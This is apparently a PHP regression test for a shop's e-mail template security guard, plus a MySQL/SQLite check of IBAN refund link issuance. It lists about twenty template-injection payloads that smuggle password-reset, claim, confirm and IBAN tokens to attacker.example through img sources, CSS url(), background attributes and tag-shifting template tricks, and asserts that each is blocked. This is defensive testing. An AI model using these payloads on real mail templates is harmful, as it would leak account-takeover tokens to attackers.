<?php

// R72 (review round 31, high 1): the e-mail template guard only checked that the text before a secret link ended in
// " href='", so a manager (emails.manage) could save <img src="https://x/?c= href='{{reset_url}}'"> (or the same inside a
// <style> url()) and receive every password reset token; claim_url and confirm_url were not secret at all.
// R71 (review round 30, high 1): ManualRefundPayout::issueIbanToken compared the DATETIME iban_confirmed_at with '', which
// MySQL in strict mode refuses (1292) — no IBAN link was ever issued there. SQLite always, MySQL/MariaDB via TEST_MYSQL_DSN.
echo "\n--- R72 template secrets (attribute-exact href, style, claim/confirm) + R71 IBAN link on MySQL ---\n";

// 1. Every way the review found (and its neighbours) is refused; a real link is not.
$r72sLeaks = [
    'img src carrying " href=\'"' => ['reset_url', '<p>{{expires_in}}</p><img src="https://attacker.example/c?x= href=\'{{reset_url}}\'" alt="">'],
    'style url() with a fake tag' => ['reset_url', '<style>/*<a*/ .x{background:url("https://attacker.example/c? href=\'{{reset_url}}\'")}</style><div class="x">x</div>'],
    'style url() plain' => ['reset_url', '<style>.x{background:url(https://attacker.example/c?{{reset_url}})}</style>'],
    'title of a link' => ['reset_url', '<a title="x href=\'{{reset_url}}\'" href="https://shop.example/">x</a>'],
    'second href (the first wins)' => ['reset_url', '<a href="https://attacker.example/" href="{{reset_url}}">x</a>'],
    'part of an href' => ['reset_url', '<a href="https://attacker.example/?u={{reset_url}}">x</a>'],
    'attribute name' => ['reset_url', '<a {{reset_url}} href="https://shop.example/">x</a>'],
    'block tag inside the link tag' => ['reset_url', '<a href="https://attacker.example/?{{#if expires_in}}" title="{{/if}}{{reset_url}}">x</a>'],
    'href of an area' => ['reset_url', '<area href="{{reset_url}}">'],
    'Outlook conditional comment' => ['reset_url', '<!--[if mso]><img src="https://attacker.example/c?{{reset_url}}"><![endif]-->'],
    'comment holding href=' => ['reset_url', '<!-- href=\'{{reset_url}}\' -->'],
    'claim_url in an img' => ['claim_url', '<a href="{{claim_url}}">Set</a><img src="https://attacker.example/t.gif?u={{claim_url}}" alt="">'],
    'confirm_url in an img' => ['confirm_url', '<a href="{{confirm_url}}">Yes</a><img src="https://attacker.example/t.gif?u={{confirm_url}}" alt="">'],
    'iban_url in a background' => ['iban_url', '<td background="https://attacker.example/{{iban_url}}">x</td>'],
    // Capability review: a block tag outside the link changes the tags once rendered (the source looks like a separate link).
    'else branch closing an earlier src' => ['reset_url', "<img src='https://attacker.example/c?{{#if reset_url}}{{else}}'{{/if}}><a href=\"{{reset_url}}\">Reset</a>'>"],
    'block tag right after <' => ['reset_url', "<{{#if reset_url}}{{else}}x{{/if}}img src='https://attacker.example/?c=<a href=\"{{reset_url}}\">x</a>'>"],
    // Capability review run 780: a plain {{var}} that renders empty (or as a tag name) changes the tags as a block tag does.
    'empty variable right after <' => ['iban_url', "<{{iban_masked}}img src='https://attacker.example/?c=<a href=\"{{iban_url}}\">x</a>'>"],
    'empty rma_number right after <' => ['iban_url', "<{{rma_number}}img src='https://attacker.example/?c=<a href=\"{{iban_url}}\">x</a>'>"],
    'variable between = and a quote' => ['iban_url', "<img src={{rma_number}}'https://attacker.example/?c=><a href=\"{{iban_url}}\">x</a>'>"],
];
foreach ($r72sLeaks as $r72sCase => [$r72sVar, $r72sHtml]) {
    assert_true(in_array($r72sVar, EmailTemplates::secretLeaks('Subject', $r72sHtml, ''), true), "R72 high 1: {$r72sCase} is refused ({$r72sVar})");
}
$r72sLinks = [
    'double quotes' => '<a href="{{reset_url}}">Reset</a>',
    'single quotes, other attributes' => '<a class="btn" style="color:#fff" href=\'{{reset_url}}\' title="Reset">Reset</a>',
    'unquoted, upper case' => '<A HREF={{reset_url}}>Reset</A>',
    'stand-alone text' => '<p>Open {{reset_url}} in your browser.</p>',
    'link inside an if block' => '{{#if expires_in}}<a href="{{reset_url}}">Reset</a>{{/if}}',
    'if/else in text next to the link' => '<p>{{#if expires_in}}Valid {{expires_in}}.{{else}}Valid today.{{/if}} <a href="{{reset_url}}">Reset</a></p>',
];
foreach ($r72sLinks as $r72sCase => $r72sHtml) {
    assert_equals([], EmailTemplates::secretLeaks('Subject', $r72sHtml, ''), "R72 high 1: a real link is kept ({$r72sCase})");
}
assert_true(in_array('claim_url', EmailTemplates::SECRET_VARIABLES, true) && in_array('confirm_url', EmailTemplates::SECRET_VARIABLES, true),
    'R72 high 1: claim_url and confirm_url are secret variables');

// 2. The admin save path refuses the review's template; every shipped template still passes.
$r72sErrors = EmailTemplates::validate('account_password_reset', 'Reset', '<p>{{customer_name}} {{expires_in}} <a href="{{reset_url}}">Reset</a></p>'
    . '<img src="https://attacker.example/c?x= href=\'{{reset_url}}\'" alt="">', '');
assert_true(implode(' ', $r72sErrors) !== '' && str_contains(implode(' ', $r72sErrors), 'reset_url'), 'R72 high 1: the manager\'s reset template is not saved');
$r72sShift = "<p>{{customer_name}} {{expires_in}}</p><img src='https://attacker.example/c?{{#if reset_url}}{{else}}'{{/if}}><a href=\"{{reset_url}}\">Reset</a>'>";
assert_true(str_contains(implode(' ', EmailTemplates::validate('account_password_reset', 'Reset', $r72sShift, '')), 'reset_url'),
    'R72 high 1 (capability review): a block tag that moves the link into an <img src> once rendered is not saved');
// Send time: an override stored under the older guard is not sent; the file template is.
$r72sDb = Db::get();
$r72sDb->prepare("DELETE FROM email_template_overrides WHERE store_id = ? AND template = 'account_password_reset' AND locale = 'en'")->execute([StoreContext::current()->id()]);
$r72sDb->prepare("INSERT INTO email_template_overrides (store_id, template, locale, subject, html, body_text, updated_by, updated_at) VALUES (?, 'account_password_reset', 'en', 'Reset', ?, '', 'r72s', ?)")
    ->execute([StoreContext::current()->id(), $r72sShift, gmdate('Y-m-d H:i:s')]);
try {
    $r72sMail = MailService::render('account_password_reset', 'en', ['customer_name' => 'C', 'expires_in' => '1 h', 'reset_url' => 'https://shop.example/r?token=R72SSECRET']);
    assert_true(!str_contains($r72sMail['html'], 'attacker.example') && str_contains($r72sMail['html'], 'R72SSECRET'),
        'R72 high 1 (capability review): a stored override that would put the token into a foreign <img src> is not sent (the file template is)');
} finally {
    $r72sDb->prepare("DELETE FROM email_template_overrides WHERE store_id = ? AND template = 'account_password_reset' AND locale = 'en'")->execute([StoreContext::current()->id()]);
}
// Capability review run 780: the refund_account override with an empty {{iban_masked}} right after "<" is neither saved nor sent.
$r72sEmpty = "<p>{{customer_name}} {{order_number}}</p><{{iban_masked}}img src='https://attacker.example/?c=<a href=\"{{iban_url}}\">x</a>'>";
assert_true(str_contains(implode(' ', EmailTemplates::validate('refund_account', 'S', $r72sEmpty, '')), 'iban_url'),
    'R72 high 1 (capability review run 780): an empty variable right after "<" that moves the IBAN link into an <img src> is not saved');
$r72sDb->prepare("DELETE FROM email_template_overrides WHERE store_id = ? AND template = 'refund_account' AND locale = 'en'")->execute([StoreContext::current()->id()]);
$r72sDb->prepare("INSERT INTO email_template_overrides (store_id, template, locale, subject, html, body_text, updated_by, updated_at) VALUES (?, 'refund_account', 'en', 'S', ?, '', 'r72s', ?)")
    ->execute([StoreContext::current()->id(), $r72sEmpty, gmdate('Y-m-d H:i:s')]);
try {
    $r72sMail = MailService::render('refund_account', 'en', ['has_iban' => false, 'iban_masked' => '', 'customer_name' => 'C', 'order_number' => '1',
        'iban_url' => 'https://shop.example/?page=refund-account&t=R72SECRET']);
    assert_true(!str_contains($r72sMail['html'], 'attacker.example') && str_contains($r72sMail['html'], 'R72SECRET'),
        'R72 high 1 (capability review run 780): that stored override is not sent with the token in a foreign <img src> (the file template is)');
} finally {
    $r72sDb->prepare("DELETE FROM email_template_overrides WHERE store_id = ? AND template = 'refund_account' AND locale = 'en'")->execute([StoreContext::current()->id()]);
}
// The send-time guard also reads what is sent: the rendered HTML (secrets as markers) is checked tag by tag, whatever the source looked like.
$r72sMarkers = ['iban_url' => 'bbesecret' . bin2hex(random_bytes(8))];
$r72sRendered = MailService::renderString($r72sEmpty, ['iban_masked' => '', 'customer_name' => 'C', 'order_number' => '1'] + $r72sMarkers);
assert_equals(['iban_url'], EmailTemplates::renderedLeaks(['subject' => 'S', 'html' => $r72sRendered, 'text' => ''], $r72sMarkers),
    'R72 high 1 (capability review run 780): the rendered mail with the token inside an <img src> is caught at send time');
$r72sRealLink = MailService::renderString((string)EmailTemplates::fileSource('refund_account', 'en')['html'], ['has_iban' => false, 'iban_masked' => '', 'customer_name' => 'C', 'order_number' => '1'] + $r72sMarkers);
assert_equals([], EmailTemplates::renderedLeaks(['subject' => 'S', 'html' => $r72sRealLink, 'text' => ''], $r72sMarkers),
    'R72 high 1 (capability review run 780): the shipped refund_account mail, rendered, passes the send-time check');
$r72sShipped = [];
foreach (array_map('basename', glob(dirname(TEST_CLI_DIR) . '/templates/emails/*', GLOB_ONLYDIR) ?: []) as $r72sLocale) {
    foreach (EmailTemplates::templates() as $r72sTemplate) {
        $r72sSource = EmailTemplates::fileSource($r72sTemplate, $r72sLocale);
        $r72sFound = EmailTemplates::secretLeaks((string)($r72sSource['subject'] ?? ''), (string)($r72sSource['html'] ?? ''), (string)($r72sSource['text'] ?? ''));
        if ($r72sFound !== []) $r72sShipped[] = "{$r72sLocale}/{$r72sTemplate}: " . implode(',', $r72sFound);
        // Run 780: rendered with every other variable filled, then empty, a shipped mail passes the send-time check too.
        $r72sSecrets = EmailTemplates::secretMarkers(array_fill_keys(EmailTemplates::SECRET_VARIABLES, 'x'));
        foreach (['filled' => 'X1', 'empty' => ''] as $r72sMode => $r72sValue) {
            $r72sVars = array_replace(array_fill_keys(EmailTemplates::allowedVariables($r72sTemplate), $r72sValue), $r72sSecrets);
            $r72sOut = ['subject' => MailService::renderString((string)($r72sSource['subject'] ?? ''), $r72sVars, false),
                'html' => MailService::renderString((string)($r72sSource['html'] ?? ''), $r72sVars),
                'text' => (string)($r72sSource['text'] ?? '') === '' ? '' : MailService::renderString((string)$r72sSource['text'], $r72sVars, false)];
            $r72sFound = EmailTemplates::renderedLeaks($r72sOut, $r72sSecrets);
            if ($r72sFound !== []) $r72sShipped[] = "{$r72sLocale}/{$r72sTemplate} rendered {$r72sMode}: " . implode(',', $r72sFound);
        }
    }
}
assert_equals([], $r72sShipped, 'R72 high 1: no shipped template trips the stricter guard');

// 3. R71 high 1: a link for an unconfirmed IBAN typed on the public form is issued — on MySQL too; a confirmed one gets none.
$r72sRoot = test_fixture_path('r72s-iban');
@mkdir($r72sRoot, 0700, true);
file_put_contents($r72sRoot . '/child.php', <<<'PHP'
<?php
[, $root, $driver, $target, $dir] = $argv;
require $root . '/src/autoload.php';
$db = $driver === 'mysql'
    ? new PDO(getenv('TEST_MYSQL_DSN'), getenv('TEST_MYSQL_USER') ?: 'root', getenv('TEST_MYSQL_PASS') ?: '', [PDO::ATTR_EMULATE_PREPARES => false])
    : new PDO('sqlite:' . $target);
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$db->setAttribute(PDO::ATTR_DEFAULT_FETCH_MODE, PDO::FETCH_ASSOC);
if ($driver === 'mysql') {
    $db->exec("CREATE DATABASE `{$target}` CHARACTER SET utf8mb4");
    $db->exec("USE `{$target}`");
}
$out = [];
try {
    Db::init($db, $driver);
    (new Migrator($db, $root . '/migrations', $dir . '/migrate-' . $driver . '.lock'))->apply();
    Bootstrap::initStoreContext('/', '', 'default');
    $insert = $db->prepare("INSERT INTO rma_requests (store_id, rma_number, order_id, status, refund_iban, iban_source, iban_confirmed_at) VALUES ('default', ?, 1, 'requested', ?, ?, ?)");
    foreach (['unconfirmed' => null, 'confirmed' => gmdate('Y-m-d H:i:s')] as $case => $at) {
        $insert->execute(['R72S-' . $case, 'SK3112000000198742637541', ManualRefundPayout::SOURCE_WITHDRAWAL_FORM, $at]);
        $id = (int)$db->lastInsertId();
        try {
            $out[$case] = ManualRefundPayout::issueIbanToken($id) !== '' ? 'issued' : 'none';
        } catch (Throwable $e) {
            $out[$case] = get_class($e) . ': ' . $e->getMessage();
        }
    }
} finally {
    if ($driver === 'mysql') $db->exec("DROP DATABASE IF EXISTS `{$target}`");
}
echo 'R72SRESULT' . json_encode($out) . "\n";
PHP);
$r72sDrivers = ['sqlite' => $r72sRoot . '/iban.sqlite'];
if (getenv('TEST_MYSQL_DSN')) $r72sDrivers['mysql'] = 'bbe_r72s_iban_' . getmypid() . '_' . bin2hex(random_bytes(4)) . '_test';
else print "  [SKIP] R71 high 1 IBAN link on native MySQL/MariaDB (set TEST_MYSQL_DSN)\n";
foreach ($r72sDrivers as $r72sDriver => $r72sTarget) {
    $r72sOut = [];
    exec(implode(' ', array_map('escapeshellarg', [PHP_BINARY, $r72sRoot . '/child.php', dirname(TEST_CLI_DIR), $r72sDriver, $r72sTarget, $r72sRoot])) . ' 2>&1', $r72sOut);
    $r72sRaw = implode("\n", $r72sOut);
    $r72sAt = strrpos($r72sRaw, 'R72SRESULT');
    $r72sResult = $r72sAt === false ? substr($r72sRaw, 0, 600) : json_decode(substr($r72sRaw, $r72sAt + 10), true);
    assert_equals(['unconfirmed' => 'issued', 'confirmed' => 'none'], $r72sResult,
        "R71 high 1 {$r72sDriver}: an unconfirmed form IBAN gets its e-mailed link, a confirmed one none (no DATETIME = '' error)");
}
